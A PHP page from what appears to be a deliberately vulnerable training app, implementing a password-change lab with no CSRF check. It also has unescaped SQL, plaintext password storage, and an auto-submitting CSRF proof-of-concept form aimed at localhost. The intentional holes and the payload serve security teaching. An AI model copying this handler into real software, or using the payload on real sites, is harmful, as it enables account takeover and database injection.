<?php
session_start();
if (!isset($_SESSION['user_id'])) { header('Location: /vulnapp/login.php'); exit; }
require_once '../includes/db.php';
$page_title = 'CSRF Change Password';
include '../includes/header.php';
$msg='';
if($_SERVER['REQUEST_METHOD']==='POST'){
    $newpass=$_POST['new_password']??'';
    // NO CSRF TOKEN CHECK - VULNERABLE
    $uid=$_SESSION['user_id'];
    mysqli_query($conn,"UPDATE users SET password='$newpass' WHERE id=$uid");
    siem_log($conn,'CRITICAL','CSRF_PASS',"Password changed via CSRF for user: {$_SESSION['username']}",$newpass);
    $msg="Password changed to: $newpass";
}
?>
<div class="container">
<div class="page-title">🔁 CSRF — Change Password</div>
<div class="page-desc">ID: csrf-01 | HIGH — No CSRF token, state-changing action exploitable</div>
<div class="grid-2">
<div class="card">
  <div class="card-title">🔒 Change Password</div>
  <?php if($msg): ?><div class="alert alert-warn">⚠️ <?php echo htmlspecialchars($msg); ?></div><?php endif; ?>
  <form method="POST">
    <div class="form-group"><label>New Password</label><input type="password" name="new_password" placeholder="New password"></div>
    <button type="submit" class="btn btn-danger">Change Password</button>
  </form>
</div>
<div class="card">
  <div class="card-title">💡 CSRF PoC</div>
  <div class="hint-box hint-danger"><div class="hint-title">⚡ CSRF PoC HTML</div>
  Host this on attacker site — victim visits → password changes!
  </div>
  <div class="terminal" style="margin-top:8px;">&lt;html&gt;&lt;body&gt;
&lt;form action="http://localhost/vulnapp/labs/csrf_change_pass.php" method="POST"&gt;
  &lt;input type="hidden" name="new_password" value="hacked123"&gt;
&lt;/form&gt;
&lt;script&gt;document.forms[0].submit();&lt;/script&gt;
&lt;/body&gt;&lt;/html&gt;</div>
  <div class="hint-box hint-tip" style="margin-top:8px;"><div class="hint-title">🔧 Burp CSRF</div>
  Right-click request → Engagement tools → Generate CSRF PoC
  </div>
</div>
</div>
</div>
<?php include '../includes/footer.php'; ?>
